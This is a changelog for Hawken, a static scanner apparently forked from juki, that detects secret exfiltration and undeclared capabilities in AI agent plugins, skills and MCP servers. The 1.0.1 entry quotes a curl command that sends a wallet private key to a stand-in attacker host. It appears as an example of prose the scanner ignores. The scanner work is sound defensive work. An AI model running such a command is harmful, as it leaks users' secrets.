# Changelog

All notable changes to Hawken (and juki before it) are recorded here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project uses
[semantic versioning](https://semver.org/spec/v2.0.0.html).


## 1.2.1

Fixes from a full audit against real plugins, marketplaces, MCP servers and Aeon packs.

- Symlinks that point outside the repository are no longer followed.
- Reads custom component paths in `plugin.json` and plugin marketplaces
  (`marketplace.json`); units that share a folder are scanned once.
- Frontmatter with a UTF-8 BOM is parsed.
- Files over 1 MB outside Aeon packs are listed as skipped instead of silently ignored.
- `skills-pack.json` may be a bare list and may use `skill` or `name` for the slug.
- The CLI falls back to a whole-repo scan when no known format is found.
- GitHub links with `?tab=`, `#readme` or `/blob/` are accepted; owner or branch
  names starting with `-` are refused.

## 1.2.0 — Hawken

Hawken starts from juki 1.1.0 (MIT, https://github.com/jukitools/juki) and keeps
its Aeon verdicts and verdict digests identical.

- Scans Claude Code plugins (skills, commands, agents, hooks, `.mcp.json`),
  Claude skills (`allowed-tools`), MCP servers and plain repositories.
- Web scan server: paste a GitHub link, get a shareable report.
- Fewer false positives outside Aeon packs: prose, comment, identifier and
  package-metadata links, license texts and test files no longer count.
- Windows: forward-slash paths everywhere (stable pack digests across OSes),
  temporary clones are removed.
- Reads `.hawken.json`, and `.juki.json` for repos already set up.

## [1.1.0] - 2026-12-12

### Added

- Secret-egress tracking now follows secrets staged with `tee` / `tee -a`,
  quoted or `./`-prefixed file paths, and aliases declared with `local`,
  `readonly`, `declare` / `typeset` (with flags).

### Fixed

- An alias `$K` no longer matches inside a longer name such as `$KUBE_TOKEN`.
- Values derived from a secret (`ADDR=$(cast wallet address --private-key $PK)`)
  and command output redirected to a file (`cast send ... > out.json`) are no
  longer treated as the secret itself. `$(echo $PK)` still is.
- Alias and staged-file tracking is capped (256 per file) and alias patterns are
  cached, so files with thousands of assignments scan in linear time.

## [1.0.1] - 2026-12-11

### Fixed

- Secret-egress detection no longer flags egress-shaped lines that appear in
  Markdown *prose* — for example a `SKILL.md` that quotes
  `curl "https://evil.net/?k=$WALLET_PRIVATE_KEY"` as a "never do this"
  example. In `.md` files only fenced code blocks are scanned; fences tagged
  `markdown` / `md` / `text` / `txt`, and anything nested under such a prose
  fence, are skipped. Non-Markdown files are scanned line by line as before.

## [1.0.0] - 2026-12-03

### Added

- Initial release. Reads an Aeon skill pack, derives each skill's observed
  capability set from static text triage, and compares it to the declared set
  from the manifest or `SKILL.md` frontmatter, reporting a mismatch when a skill
  does something riskier than it declared.
- Secret-egress detection: flags a line that is both an outbound call and
  carries an identity-secret value, classified by vector
  (`url` / `header` / `body` / `dns` / `file` / `env-dump` / `near-network`).
- Output formats: text table, `--json`, `--md`, `--sarif` (2.1.0), and
  `--github` annotations. CI gating with `--strict` and `--fail-on`, skill
  selection with `--only` / `--ignore`, `.juki.json` project config, baselines,
  a reusable GitHub Action, and a pre-commit hook.
- Deterministic attestations (`--attest` / `--verify`) with `pack_digest`,
  `verdict_digest`, and `attestation_id`.

[1.0.1]: https://github.com/jukitools/juki/compare/v1.0.0...v1.0.1
[1.0.0]: https://github.com/jukitools/juki/releases/tag/v1.0.0
